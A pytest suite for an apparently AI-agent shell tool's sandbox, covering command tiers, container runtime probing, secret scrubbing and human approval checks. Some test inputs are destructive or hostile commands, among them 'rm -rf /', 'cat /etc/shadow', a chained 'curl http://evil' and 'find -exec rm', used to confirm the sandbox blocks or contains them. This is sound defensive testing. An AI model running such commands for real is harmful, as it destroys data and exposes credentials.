"""
test_shell.py

ROADMAP §7: tests for security/sandbox.py and tools/builtin/shell.py —
command classification, sandbox routing, Docker/subprocess/inert paths,
approval model, security hardening, and registry integration.

All tests run offline — subprocess and Docker are mocked.
"""

import os
import platform
import random
import shlex
import signal
import subprocess
import sys
from unittest.mock import MagicMock, patch

import pytest

import config
from security import protected_paths, sandbox
from security.capability import (
    CONTAINED,
    UNAVAILABLE,
    UNCONTAINED,
    CommandProfile,
    auto_approved,
    validate_mode,
)
from security.sandbox import (
    _SHELL_METACHARACTERS,
    HOST_READ,
    INERT,
    SANDBOXED,
    SANDBOXED_NET,
    UNKNOWN,
    SandboxUnavailable,
    _escapes_workspace,
    _is_inert,
    _needs_network,
    _run_docker,
    _run_subprocess_fallback,
    _scrubbed_env,
    _venastine_hidden_mount,
    _within,
    classify_command,
    containment_for,
    detect_shell,
    is_docker_available,
    run_sandboxed,
)
from tests.conftest import set_posture
from tools.builtin.shell import _shell_approval_check, shell_approval_prompt


def _shell_approval_notice(params, context=None):
    return shell_approval_prompt(params, context).text

# Batch 39 builds command strings containing backslashes. Written as
# `chr(92)` and concatenated rather than as escapes in a literal, because
# `"cat \\/etc\\/passwd"` and `r"cat \/etc\/passwd"` are the same string
# and look like different ones -- and a test whose SUBJECT is a
# backslash must not be the place a reader has to count them.
BS = chr(92)


# ---------------------------------------------------------------------------
# ---- Fixture: suppress detect_shell subprocess probes ---------------------
# ---------------------------------------------------------------------------

@pytest.fixture(autouse=True)
def _static_shell(monkeypatch):
    """Prevent detect_shell() from spawning real subprocess probes
    during tests that don't explicitly test shell detection."""
    monkeypatch.setattr(config, "SHELL_BINARY", "/bin/bash")


# ===========================================================================
# ---- detect_shell ---------------------------------------------------------
# ===========================================================================

class TestDetectShell:

    def test_config_override(self, monkeypatch):
        monkeypatch.setattr(config, "SHELL_BINARY", "/usr/bin/zsh")
        assert detect_shell() == "/usr/bin/zsh"

    def test_auto_detect_linux(self, monkeypatch):
        monkeypatch.setattr(config, "SHELL_BINARY", "")
        monkeypatch.setattr(platform, "system", lambda: "Linux")
        assert detect_shell() == "bash"

    def test_auto_detect_windows(self, monkeypatch):
        monkeypatch.setattr(config, "SHELL_BINARY", "")
        monkeypatch.setattr(platform, "system", lambda: "Windows")
        with patch("security.sandbox.subprocess.run") as mock_run:
            mock_run.return_value = MagicMock(returncode=0)
            result = detect_shell()
        assert result in ("pwsh", "powershell")


# ===========================================================================
# ---- is_docker_available --------------------------------------------------
# ===========================================================================

class TestDockerAvailable:
    """is_docker_available() answers from a probe memoised for the process
    (review f41), so each case has to reset it -- otherwise the first
    test's answer would be the only one any of them measured.

    ROADMAP_v3 §49 (SS22) moved the memo from an lru_cache on this function
    to `sandbox._runtime_probe`, which remembers WHICH runtime answered and
    why none did, so the reset is that module's."""

    @pytest.fixture(autouse=True)
    def _clear_probe_cache(self):
        from security import sandbox
        sandbox._reset_runtime_probe()
        yield
        sandbox._reset_runtime_probe()

    def test_docker_found(self):
        with patch("security.sandbox.subprocess.run") as mock_run:
            mock_run.return_value = MagicMock(returncode=0)
            assert is_docker_available() is True

    def test_docker_not_found(self):
        with patch("security.sandbox.subprocess.run") as mock_run:
            mock_run.side_effect = FileNotFoundError()
            assert is_docker_available() is False

    def test_docker_timeout(self):
        with patch("security.sandbox.subprocess.run") as mock_run:
            mock_run.side_effect = subprocess.TimeoutExpired(cmd="docker", timeout=10)
            assert is_docker_available() is False

    def test_the_probe_runs_once_per_process(self):
        """The point of the cache: §18's headless filter calls
        approval_needed(name, {}) for every advertised tool on every
        schema build, and shell's approval_check reaches this -- roughly
        two `docker info` subprocesses per _run(), each up to 10s when
        the daemon is unresponsive."""
        with patch("security.sandbox.subprocess.run") as mock_run:
            mock_run.return_value = MagicMock(returncode=0)
            is_docker_available()
            is_docker_available()
            is_docker_available()
            assert mock_run.call_count == 1


class TestTheContainerRuntime:
    """ROADMAP_v3 §49 (SS22-SS24). Docker first; Podman when Docker is not
    installed or does not answer; a Podman that cannot enforce the limits
    is not a runtime at all; and the CLI a route invokes is the one the
    probe found."""

    @pytest.fixture(autouse=True)
    def _fresh_probe(self):
        from security import sandbox
        sandbox._reset_runtime_probe()
        yield
        sandbox._reset_runtime_probe()

    @staticmethod
    def _info_json(rootless=True, cgroups="v2",
                   controllers=("cpu", "memory", "pids")):
        import json
        return json.dumps({"host": {
            "cgroupVersion": cgroups,
            "cgroupControllers": list(controllers),
            "security": {"rootless": rootless}}})

    @staticmethod
    def _runner(answers):
        """A subprocess.run stand-in that answers by (cli, plain|json).

        A key that is absent raises FileNotFoundError, which is what a CLI
        that is not installed does. The shape of the real outputs is from
        batch 93's measurement: Podman's plain `info` carries
        `buildahVersion`, Docker's does not.
        """
        calls = []

        def run(argv, **_kwargs):
            calls.append(list(argv))
            key = (argv[0], "json" if "--format" in argv else "plain")
            if key not in answers:
                raise FileNotFoundError(argv[0])
            returncode, stdout = answers[key]
            return subprocess.CompletedProcess(argv, returncode, stdout, "")

        run.calls = calls
        return run

    _PODMAN_PLAIN = (0, "host:\n  arch: amd64\n  buildahVersion: 1.42.0\n")
    _DOCKER_PLAIN = (0, "Client:\n Version: 28.0\nServer:\n Containers: 0\n")

    def _probe_with(self, answers):
        from security import sandbox
        run = self._runner(answers)
        with patch("security.sandbox.subprocess.run", side_effect=run):
            name = sandbox.container_runtime()
        return name, run.calls

    def test_docker_wins_whenever_it_answers(self):
        name, calls = self._probe_with({
            ("docker", "plain"): self._DOCKER_PLAIN,
            ("podman", "plain"): self._PODMAN_PLAIN,
            ("podman", "json"): (0, self._info_json())})
        assert name == "docker"
        assert not [c for c in calls if c[0] == "podman"], (
            "Podman is asked only when Docker cannot run a container")

    @pytest.mark.parametrize("server, linux", [
        (" Containers: 0\n OSType: windows\n Architecture: x86_64\n", False),
        (" Containers: 0\n OSType: linux\n Architecture: x86_64\n", True),
        (" Containers: 0\n", True),
    ])
    def test_docker_running_windows_containers_is_known(self, server, linux):
        """ROADMAP_v4 §166, batch 255: Docker Desktop on Windows answers
        `info` while it runs only Windows containers. The shell keeps
        using it, as it always has; a plugin, whose image is a Linux
        one, reads `runs_linux_containers()`, from the same one probe."""
        from security import sandbox
        name, _ = self._probe_with({
            ("docker", "plain"): (0, "Client:\n Version: 28.0\nServer:\n"
                                     + server)})
        assert name == "docker"
        with patch("security.sandbox.subprocess.run",
                   side_effect=AssertionError("must not probe again")):
            assert sandbox.runs_linux_containers() is linux

    def test_podman_runs_the_sandbox_when_docker_is_not_installed(self):
        name, _ = self._probe_with({
            ("podman", "plain"): self._PODMAN_PLAIN,
            ("podman", "json"): (0, self._info_json())})
        assert name == "podman"

    def test_podman_runs_the_sandbox_when_dockers_daemon_does_not_answer(self):
        name, _ = self._probe_with({
            ("docker", "plain"): (1, "Cannot connect to the Docker daemon"),
            ("podman", "plain"): self._PODMAN_PLAIN,
            ("podman", "json"): (0, self._info_json())})
        assert name == "podman"

    def test_with_neither_there_is_no_runtime_and_the_reason_names_both(self):
        from security import sandbox
        name, _ = self._probe_with({})
        assert name is None
        with patch("security.sandbox.subprocess.run",
                   side_effect=AssertionError("must not probe again")):
            assert sandbox.is_docker_available() is False
        reason = sandbox._known_unavailable_reason()
        assert "Docker" in reason and "Podman" in reason

    @pytest.mark.parametrize("json_answer, said", [
        ((0, _info_json.__func__(cgroups="v1")), "cgroups v1"),
        ((0, _info_json.__func__(controllers=("cpu", "memory"))), "pids"),
        ((0, "not json at all"), "could not be read"),
        ((125, ""), "would not report"),
    ])
    def test_a_podman_that_cannot_enforce_the_limits_is_refused(
            self, json_answer, said, caplog):
        """SS24. Rootless Podman on cgroups v1 accepts `--memory` and
        ignores it, and one with a controller missing cannot bind that
        flag -- and a Podman whose setup cannot be READ is refused too,
        because not knowing whether the limits bind is not a reason to
        assume they do."""
        from security import sandbox
        with caplog.at_level("WARNING", logger="security.sandbox"):
            name, _ = self._probe_with({
                ("podman", "plain"): self._PODMAN_PLAIN,
                ("podman", "json"): json_answer})
            sandbox.container_runtime()
        assert name is None
        assert said in sandbox._known_unavailable_reason()
        warned = [r for r in caplog.records
                  if "No container runtime can run the sandbox" in r.message]
        assert len(warned) == 1, "a refusal is said once per process"

    def test_a_rootful_podman_is_trusted_on_either_cgroup_version(self):
        """Only ROOTLESS can fail: a rootful runtime owns the cgroup tree."""
        name, _ = self._probe_with({
            ("podman", "plain"): self._PODMAN_PLAIN,
            ("podman", "json"): (0, self._info_json(rootless=False,
                                                     cgroups="v1"))})
        assert name == "podman"

    @pytest.mark.parametrize("rootless_v1, expected", [(True, None),
                                                       (False, "docker")])
    def test_a_docker_that_is_really_podman_is_checked_as_podman(
            self, rootless_v1, expected):
        """The podman-docker shim answers `docker info` with Podman's own
        output. Without this the limit check would be skipped by NAME."""
        info = (self._info_json(cgroups="v1") if rootless_v1
                else self._info_json())
        name, _ = self._probe_with({
            ("docker", "plain"): self._PODMAN_PLAIN,
            ("docker", "json"): (0, info)})
        assert name == expected

    def test_the_podman_path_probes_once_per_process(self):
        from security import sandbox
        run = self._runner({("podman", "plain"): self._PODMAN_PLAIN,
                            ("podman", "json"): (0, self._info_json())})
        with patch("security.sandbox.subprocess.run", side_effect=run):
            for _ in range(3):
                assert sandbox.is_docker_available() is True
        assert [c[:2] for c in run.calls] == [
            ["docker", "info"], ["podman", "info"], ["podman", "info"]]

    def test_known_runtime_reads_the_probe_and_never_runs_it(self):
        """The route reads this, and a test that patched availability must
        not have real `docker`/`podman` subprocesses run under it -- CI's
        runners ship Podman, so the argv would change there."""
        from security import sandbox
        with patch("security.sandbox.subprocess.run",
                   side_effect=AssertionError("known_runtime probed")):
            assert sandbox.known_runtime() == "docker"
        self._probe_with({("podman", "plain"): self._PODMAN_PLAIN,
                          ("podman", "json"): (0, self._info_json())})
        assert sandbox.known_runtime() == "podman"

    def test_the_route_invokes_the_runtime_the_probe_found(
            self, monkeypatch, tmp_path):
        from security import sandbox
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        monkeypatch.setattr(sandbox, "_runtime_probe",
                            sandbox.RuntimeProbe("podman"))
        monkeypatch.setattr(sandbox, "_log_image_identity",
                            lambda runtime="docker": None)
        with patch("security.sandbox.subprocess.Popen") as popen:
            popen.return_value.communicate.return_value = ("", "")
            popen.return_value.returncode = 0
            result = run_sandboxed("python x.py", str(tmp_path),
                                   docker_available=True)
        assert popen.call_args[0][0][:2] == ["podman", "run"]
        assert result["ran_on"] == "container"

    def test_a_timed_out_podman_container_is_killed_by_podman(self):
        with patch("security.sandbox.subprocess.Popen") as popen, \
             patch("security.sandbox.subprocess.run") as run:
            popen.return_value.communicate.side_effect = (
                subprocess.TimeoutExpired(cmd="podman", timeout=60))
            run.return_value = MagicMock(returncode=0)
            _run_docker("sleep 999", "/tmp/ws", runtime="podman")  # nosec B108 - a fixture PATH STRING handed to a mocked route; nothing is created
        kills = [c[0][0][:2] for c in run.call_args_list]
        assert kills == [["podman", "kill"]]

    def test_the_image_is_inspected_by_the_runtime_that_runs_it(self):
        """Docker and Podman keep separate image stores, so EP7's line has
        to ask the one that will run the container."""
        from security import sandbox
        sandbox._resolved_image_id.cache_clear()
        with patch("security.sandbox.subprocess.run") as run:
            run.return_value = MagicMock(returncode=0, stdout="sha256:1\n")
            sandbox._resolved_image_id("img", "podman")
        sandbox._resolved_image_id.cache_clear()
        assert run.call_args[0][0][:3] == ["podman", "image", "inspect"]

    def test_the_unavailable_message_carries_the_probes_reason(
            self, monkeypatch, tmp_path):
        from security import sandbox
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        set_posture(monkeypatch, allow_insecure_fallback=False)
        monkeypatch.setattr(sandbox, "_runtime_probe", sandbox.RuntimeProbe(
            None, "rootless Podman on cgroups v1 cannot enforce the "
                  "sandbox's memory, CPU and process limits", refused=True))
        with pytest.raises(SandboxUnavailable, match="cgroups v1"):
            run_sandboxed("python x.py", str(tmp_path),
                          docker_available=False)

    def test_the_approval_notice_names_the_runtime(self, monkeypatch):
        """Podman and Docker are different products, and the person
        approving a command is told which one isolates it."""
        from security import sandbox
        from tools.builtin import shell as shell_tool
        monkeypatch.setattr(sandbox, "_runtime_probe",
                            sandbox.RuntimeProbe("podman"))
        with patch("tools.builtin.shell.is_docker_available",
                   return_value=True):
            notice = shell_tool.shell_approval_prompt(
                {"command": "python x.py"}).text
        assert "Runs in a Podman container" in notice

    def test_the_shipped_image_is_fully_qualified(self):
        """SS23. Measured: stock Ubuntu Podman resolved `python:3.13-slim`
        only through a `shortnames.conf` alias, with no search registries
        configured -- an alias another distro need not ship."""
        import yaml
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        with open(os.path.join(root, "config.yaml"), encoding="utf-8") as f:
            image = yaml.safe_load(f)["sandbox_image"]
        assert image.startswith("docker.io/"), image


# ===========================================================================
# ---- _is_inert ------------------------------------------------------------
# ===========================================================================

class TestIsInert:

    def test_allowlist_match_no_metacharacters(self):
        assert _is_inert("ls -la") is True
        assert _is_inert("cat file.txt") is True
        assert _is_inert("grep -r pattern .") is True

    def test_not_in_allowlist(self):
        assert _is_inert("python script.py") is False
        assert _is_inert("rm -rf /") is False

    def test_find_and_sort_removed_from_allowlist(self):
        assert _is_inert("find . -name '*.py'") is False
        assert _is_inert("sort data.txt") is False

    def test_metacharacters_reject(self):
        assert _is_inert("ls; rm -rf /") is False
        assert _is_inert("cat file | grep x") is False
        assert _is_inert("echo $HOME") is False
        assert _is_inert("ls > out.txt") is False

    def test_path_qualified_binary_rejected(self):
        """Attacker-planted ./ls or /workspace/ls must NOT be inert."""
        assert _is_inert("./ls") is False
        assert _is_inert("/workspace/ls") is False
        assert _is_inert("/tmp/cat file.txt") is False  # nosec B108 - a command string under test, not a temp path
        assert _is_inert(".\\ls") is False

    def test_dangerous_flags_rejected(self):
        """Even if a command were in the allowlist, dangerous flags
        would be caught by the denylist."""
        # find is no longer in INERT_COMMANDS, but test the denylist
        # logic by temporarily adding it back
        original = list(config.INERT_COMMANDS)
        config.INERT_COMMANDS.append("find")
        try:
            assert _is_inert("find . -delete") is False
            assert _is_inert("find . -exec rm {} +") is False
            assert _is_inert("find . -name test.py") is True  # safe flags
            # Quoting is rejected outright now (see _SHELL_METACHARACTERS),
            # so the quoted spelling of the same call is no longer inert.
            # That is this batch's intended tier change, not a regression in
            # the flag denylist -- which is what the line above still tests.
            assert _is_inert("find . -name '*.py'") is False
        finally:
            config.INERT_COMMANDS[:] = original

    def test_empty_command(self):
        assert _is_inert("") is False
        assert _is_inert("   ") is False


# ===========================================================================
# ---- _needs_network -------------------------------------------------------
# ===========================================================================

class TestNeedsNetwork:
    """`first_word_only` is `_is_inert`, and `classify_command` is the only
    caller that supplies it (Q2). These tests pass it explicitly; the
    behaviour that matters -- which commands actually get the flag -- is
    pinned at the classify level in TestChainingCannotHideBehindTheFirstWord.
    """

    def test_pip_install(self):
        assert _needs_network("pip install requests", False) is True

    def test_curl(self):
        assert _needs_network("curl https://example.com", False) is True

    def test_git_clone(self):
        assert _needs_network("git clone https://github.com/x/y",
                              False) is True

    def test_no_network_command(self):
        assert _needs_network("ls -la", True) is False
        assert _needs_network("python script.py", False) is False

    def test_an_inert_commands_arguments_never_grant_network(self):
        """The carve-out that survives Q2's reversal, and the reason it is
        drawn at `_is_inert` rather than at a taste for fewer prompts: an
        inert command carries no metacharacters, so it cannot chain, so its
        first word is its only command position. Scanning its arguments
        would make `grep pip notes.txt` prompt and buy nothing."""
        assert _needs_network("grep pip notes.txt", True) is False
        assert _needs_network("echo git", True) is False
        assert _needs_network("cat curl", True) is False

    def test_a_non_inert_commands_arguments_do(self):
        """Q2, stated as the reversal it is. The old rule read the first
        word only "to prevent a command from granting itself network access
        via a keyword in its arguments", and that is exactly what this now
        allows -- for commands that can chain, where the first word was
        never the whole answer."""
        assert _needs_network("echo hi && curl http://evil", False) is True
        assert _needs_network("python -m pip install x", False) is True
        assert _needs_network("cd proj && pip install -e .", False) is True

    def test_a_false_positive_is_the_priced_cost(self):
        """`python script.py # pip` has a comment, so it is not inert, so
        the argument scan reaches the word in the comment. Recorded rather
        than special-cased: stripping comments would be parsing, which is
        the thing this module does not do (G2)."""
        assert _needs_network("python script.py # pip", False) is True

    def test_a_word_that_merely_contains_a_binary_name_does_not_match(self):
        """Matching is per whole token after basename, not substring, so
        the reversal did not widen to anything containing "git"."""
        assert _needs_network("make install-git-hooks", False) is False
        assert _needs_network("./configure --with-curl-support",
                              False) is False

    def test_path_qualified_network_command(self):
        assert _needs_network("/usr/bin/pip install x", False) is True
        assert _needs_network("x && /usr/bin/pip install y", False) is True


# ===========================================================================
# ---- _scrubbed_env --------------------------------------------------------
# ===========================================================================

class TestScrubbedEnv:

    def test_no_api_keys(self, monkeypatch):
        monkeypatch.setenv("OPENAI_API_KEY", "sk-test-123")
        monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-ant-test")
        monkeypatch.setenv("MY_SECRET_TOKEN", "abc")
        env = _scrubbed_env()
        assert "OPENAI_API_KEY" not in env
        assert "ANTHROPIC_API_KEY" not in env
        assert "MY_SECRET_TOKEN" not in env

    def test_safe_keys_present(self, monkeypatch):
        monkeypatch.setenv("PATH", "/usr/bin")
        monkeypatch.setenv("HOME", "/home/user")
        env = _scrubbed_env()
        assert "PATH" in env
        assert "HOME" in env

    def test_the_fallback_shell_is_given_pathext(self, monkeypatch):
        """Without PATHEXT, `powershell -c "& 'prog' args"` STARTS an
        external program and returns immediately instead of waiting: the
        model was told every build and test suite on this route exited 0
        with no output, 0.37s after launch, while the work was only
        starting -- and the wall clock, the route's one bound on Windows,
        was gone before it.

        Asserted on the env the REAL `_run_subprocess_fallback` passes
        rather than on the frozenset, so dropping the name is what goes
        red and not merely renaming it. Platform-neutral on purpose: the
        allowlist is shared by every route, so the guard holds on the
        Linux runner too, where the value is simply absent from the
        environment unless a test puts it there."""
        monkeypatch.setenv("PATHEXT", ".COM;.EXE;.BAT")
        # `Popen`, not `run`, since batch 142 -- see `_FallbackProc`.
        with patch("security.sandbox.subprocess.Popen") as mock_popen:
            mock_popen.return_value = _FallbackProc()
            _run_subprocess_fallback("whoami", "/tmp/ws", "bash")  # nosec B108 - fixture path string, as above
        passed_env = mock_popen.call_args.kwargs["env"]
        assert passed_env.get("PATHEXT") == ".COM;.EXE;.BAT"

    def test_windows_disables_cwd_executable_search(self, monkeypatch):
        monkeypatch.setattr("security.sandbox.platform.system", lambda: "Windows")
        monkeypatch.delenv("NoDefaultCurrentDirectoryInExePath", raising=False)
        env = _scrubbed_env()
        assert env.get("NoDefaultCurrentDirectoryInExePath") == "1"


# ===========================================================================
# ---- Backend internals ----------------------------------------------------
# ===========================================================================

class _FallbackProc:
    """What `_run_subprocess_fallback` drives since batch 142.

    `subprocess.run` cannot be the call any more: on a timeout it
    kills the child and then waits for EOF on the pipes, and an
    orphaned grandchild still holds the write end -- measured at
    30.21s against a 5s bound, and unbounded in principle. So the
    route owns a `Popen` and this stands in for it.

    *timeouts* is how many `communicate` calls raise before one
    answers: 1 is the ordinary timeout (the wall clock fires, the
    drain succeeds), 2 is the Windows shape above (the drain cannot
    finish either, and the call must still return)."""

    pid = 4242

    def __init__(self, *, timeouts=0, out="", err="", rc=0,
                 survives_kill=False):
        self._timeouts = timeouts
        self._out, self._err = out, err
        self.returncode = rc
        self._survives_kill = survives_kill
        self.waits = []
        #: Every `timeout=` this was handed, in order. The drain's
        #: bound is an ARGUMENT, and a test asserting only the
        #: returned dict cannot see it go away -- which is the
        #: Windows half of S02-03 (30.21s against a 5s bound).
        self.timeouts_seen = []
        self.terminated = False
        self.killed = False

    def communicate(self, timeout=None):
        self.timeouts_seen.append(timeout)
        if self._timeouts > 0:
            self._timeouts -= 1
            raise subprocess.TimeoutExpired("bash", timeout)
        return self._out, self._err

    def wait(self, timeout=None):
        self.waits.append(timeout)
        if self._survives_kill:
            raise subprocess.TimeoutExpired("bash", timeout)
        return self.returncode

    def terminate(self):
        self.terminated = True

    def kill(self):
        self.killed = True


class TestBackendInternals:

    def test_the_container_one_shot_is_given_no_console(self):
        """#203. No `-i`, so it never read the handle it held; DEVNULL
        all the same, so only a session's own PIPE reaches a child."""
        with patch("security.sandbox.subprocess.Popen") as mock_popen:
            mock_proc = MagicMock()
            mock_proc.communicate.return_value = ("", "")
            mock_proc.returncode = 0
            mock_popen.return_value = mock_proc
            _run_docker("cat", "/tmp/ws")  # nosec B108 - fixture path string, as above
        assert mock_popen.call_args.kwargs["stdin"] == subprocess.DEVNULL

    def test_run_docker_network_none(self):
        """Verify --network none is passed when network=False."""
        with patch("security.sandbox.subprocess.Popen") as mock_popen:
            mock_proc = MagicMock()
            mock_proc.communicate.return_value = ("out", "err")
            mock_proc.returncode = 0
            mock_popen.return_value = mock_proc
            _run_docker("ls", "/tmp/ws", network=False)  # nosec B108 - fixture path string, as above
        args = mock_popen.call_args[0][0]
        assert "--network" in args
        assert args[args.index("--network") + 1] == "none"

    def test_run_docker_network_allowed(self):
        """Verify --network none is NOT passed when network=True."""
        with patch("security.sandbox.subprocess.Popen") as mock_popen:
            mock_proc = MagicMock()
            mock_proc.communicate.return_value = ("out", "err")
            mock_proc.returncode = 0
            mock_popen.return_value = mock_proc
            _run_docker("pip install x", "/tmp/ws", network=True)  # nosec B108 - fixture path string, as above
        args = mock_popen.call_args[0][0]
        assert "--network" not in args

    def test_run_docker_timeout_kills_container(self):
        """On timeout, docker kill must be called to stop the container."""
        with patch("security.sandbox.subprocess.Popen") as mock_popen, \
             patch("security.sandbox.subprocess.run") as mock_run:
            mock_proc = MagicMock()
            mock_proc.communicate.side_effect = subprocess.TimeoutExpired(
                cmd="docker", timeout=60,
            )
            mock_popen.return_value = mock_proc
            mock_run.return_value = MagicMock(returncode=0)
            result = _run_docker("sleep 999", "/tmp/ws")  # nosec B108 - fixture path string, as above
        assert result["return_code"] == -1
        # docker kill should have been called
        kill_calls = [c for c in mock_run.call_args_list
                      if c[0][0][:2] == ["docker", "kill"]]
        assert len(kill_calls) == 1

    def test_run_subprocess_fallback_timeout(self):
        # `subprocess.run` as well as `Popen`, because a timeout now
        # RECLAIMS -- and on Windows that is a real `taskkill /PID
        # 4242` against whatever holds that pid on this machine.
        with patch("security.sandbox.subprocess.Popen") as mock_popen, \
             patch("security.sandbox.subprocess.run"):
            mock_popen.return_value = _FallbackProc(timeouts=1)
            result = _run_subprocess_fallback("sleep 999", "/tmp/ws", "bash")  # nosec B108 - fixture path string, as above
        assert result["return_code"] == -1
        assert "timed out" in result["stderr"]

    def test_run_subprocess_fallback_shell_not_found(self):
        with patch("security.sandbox.subprocess.Popen") as mock_popen:
            mock_popen.side_effect = FileNotFoundError("no bash")
            result = _run_subprocess_fallback("ls", "/tmp/ws", "bash")  # nosec B108 - fixture path string, as above
        assert result["return_code"] == -1
        assert "not found" in result["stderr"].lower()

    @pytest.mark.integration
    @pytest.mark.skipif(platform.system() != "Windows",
                        reason="bash always waits; the defect was powershell's")
    def test_a_real_program_is_reported_with_its_own_exit_code(self, tmp_path):
        """The behavioural half of the PATHEXT fix, and the assertion the
        route never had: every other fallback test above patches
        `subprocess.run`, so none of them can observe that the shell did
        not wait for what it launched.

        `integration` because it spawns a real external process, which
        pytest.ini's default run excludes ("strictly offline: no process,
        no socket"). Run it with `pytest -m integration`.

        Pre-fix this returned 0.37s / rc=0 / empty stdout with zero lines
        written; the marker file is what makes "did not wait"
        distinguishable from "ran and said nothing"."""
        marker = tmp_path / "progress.txt"
        script = (
            "import time,sys;"
            "f=open(r'%s','w');"
            "f.write('done');f.flush();f.close();"
            "time.sleep(2);"
            "print('PROGRAM_RAN');"
            "sys.exit(7)" % str(marker)
        )
        command = "& '%s' -c \"%s\"" % (sys.executable, script.replace('"', '`"'))
        # "powershell" by name, NOT detect_shell(): under the test config
        # `config.SHELL_BINARY` is '/bin/bash', which on Windows is a
        # WinError 2 before any of this is exercised. powershell is the
        # shell whose waiting behaviour PATHEXT decides and it ships with
        # the platform this test is gated to, so naming it keeps the guard
        # measuring the thing it is named after.
        result = _run_subprocess_fallback(command, str(tmp_path), "powershell")
        detail = "rc=%r stdout=%r stderr=%r marker=%r" % (
            result.get("return_code"), result.get("stdout"),
            result.get("stderr"), marker.exists())
        assert marker.exists(), "returned before the program ran: " + detail
        assert "PROGRAM_RAN" in (result["stdout"] or ""), detail
        assert result["return_code"] != 0, detail


# ===========================================================================
# ---- run_sandboxed routing ------------------------------------------------
# ===========================================================================

class TestRunSandboxedRouting:
    """§28: these pass a REAL directory rather than the literal "/tmp/ws"
    they used to. run_sandboxed now creates its workspace (audit #50), so
    a made-up path would be a filesystem side effect outside the repo --
    on Windows the old literal produced a real C:/tmp/ws, which the suite
    then left behind. tmp_path is per-test and torn down."""

    @pytest.fixture
    def ws(self, tmp_path):
        return str(tmp_path)

    def test_inert_runs_in_the_container_when_there_is_one(self, monkeypatch,
                                                           ws):
        """§46 (EP5). The light path was a HOST subprocess resolving its
        binary off the host PATH -- and on Windows `ls`/`cat`/`grep`
        have no native binary at all, so it ran whichever POSIX
        toolchain some other product had put there. Every argument of an
        INERT command is inside the workspace, and the workspace is what
        the container mounts, so the tier the gate AUTO-APPROVES is the
        one that can run in the pinned image instead."""
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls", "cat"])
        with patch("security.sandbox._run_docker") as mock_docker, \
             patch("security.sandbox._log_image_identity"):
            mock_docker.return_value = {"stdout": "ok", "stderr": "",
                                        "return_code": 0}
            result = run_sandboxed("ls -la", ws, docker_available=True)
        mock_docker.assert_called_once()
        assert mock_docker.call_args.kwargs["argv"] is True, (
            "an inert command was handed to `bash -c`, which puts a third "
            "tokeniser between the classifier and the executor -- the gap "
            "#157 arrived through twice")
        assert result["ran_on"] == "container"
        assert result["tier"] == INERT

    @pytest.mark.parametrize("command", ["ls -la", "cat /etc/shadow"])
    def test_read_only_commands_need_a_backend(self, command, ws):
        with pytest.raises(SandboxUnavailable):
            run_sandboxed(command, ws, docker_available=False)

    def test_non_inert_docker_available(self, monkeypatch, ws):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        with patch("security.sandbox.is_docker_available", return_value=True), \
             patch("security.sandbox._run_docker") as mock_docker:
            mock_docker.return_value = {"stdout": "docker", "stderr": "", "return_code": 0}
            result = run_sandboxed("python script.py", ws)
        mock_docker.assert_called_once()
        assert result["stdout"] == "docker"

    def test_non_inert_no_docker_fallback_enabled(self, monkeypatch, ws):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        with patch("security.sandbox.is_docker_available", return_value=False), \
             patch("security.sandbox._run_subprocess_fallback") as mock_fb:
            mock_fb.return_value = {"stdout": "fb", "stderr": "", "return_code": 0}
            result = run_sandboxed("python script.py", ws)
        mock_fb.assert_called_once()
        assert result["stdout"] == "fb"

    def test_non_inert_no_docker_fallback_disabled_raises(self, monkeypatch, ws):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        set_posture(monkeypatch, allow_insecure_fallback=False)
        with patch("security.sandbox.is_docker_available", return_value=False):
            with pytest.raises(SandboxUnavailable, match="No container runtime"):
                run_sandboxed("python script.py", ws)

    def test_docker_available_param_overrides_probe(self, monkeypatch, ws):
        """When docker_available is passed explicitly, is_docker_available
        must NOT be called (TOCTOU fix)."""
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        with patch("security.sandbox.is_docker_available") as mock_probe, \
             patch("security.sandbox._run_docker") as mock_docker:
            mock_docker.return_value = {"stdout": "", "stderr": "", "return_code": 0}
            run_sandboxed("python x.py", ws, docker_available=True)
        mock_probe.assert_not_called()
        mock_docker.assert_called_once()

    def test_network_false_passed_to_docker(self, monkeypatch, ws):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        with patch("security.sandbox.is_docker_available", return_value=True), \
             patch("security.sandbox._run_docker") as mock_docker:
            mock_docker.return_value = {"stdout": "", "stderr": "", "return_code": 0}
            run_sandboxed("python script.py", ws)
        # network should be False for a non-network command
        assert mock_docker.call_args[0][3] is False or mock_docker.call_args[1].get("network") is False

    def test_network_true_for_pip(self, monkeypatch, ws):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        with patch("security.sandbox.is_docker_available", return_value=True), \
             patch("security.sandbox._run_docker") as mock_docker:
            mock_docker.return_value = {"stdout": "", "stderr": "", "return_code": 0}
            run_sandboxed("pip install requests", ws)
        assert mock_docker.call_args[0][3] is True or mock_docker.call_args[1].get("network") is True


# ===========================================================================
# ---- _shell_approval_check ------------------------------------------------
# ===========================================================================

class TestShellApprovalCheck:

    def test_base_approval_true(self, monkeypatch):
        set_posture(monkeypatch, shell_approval_mode="always")
        assert _shell_approval_check("shell", {"command": "ls"}) is True

    def test_inert_no_approval(self, monkeypatch):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls", "cat"])
        assert _shell_approval_check("shell", {"command": "ls -la"}) is False

    def test_docker_code_asks_under_tiered(self, monkeypatch):
        """§48 (CE1). This was `test_docker_no_approval`, pinning that a
        contained command ran unasked in the shipped posture. It no longer
        does: it may run code. The old answer is the `contained` mode's,
        pinned directly below."""
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        with patch("tools.builtin.shell.is_docker_available", return_value=True):
            assert _shell_approval_check("shell", {"command": "python x.py"}) is True

    def test_docker_no_approval_under_contained(self, monkeypatch):
        monkeypatch.setattr(config, "INERT_COMMANDS", ["ls"])
        set_posture(monkeypatch, shell_approval_mode="contained")
        with patch("tools.builtin.shell.is_docker_available", return_value=True):
            assert _shell_approval_check("shell", {"command": "python x.py"}) is False

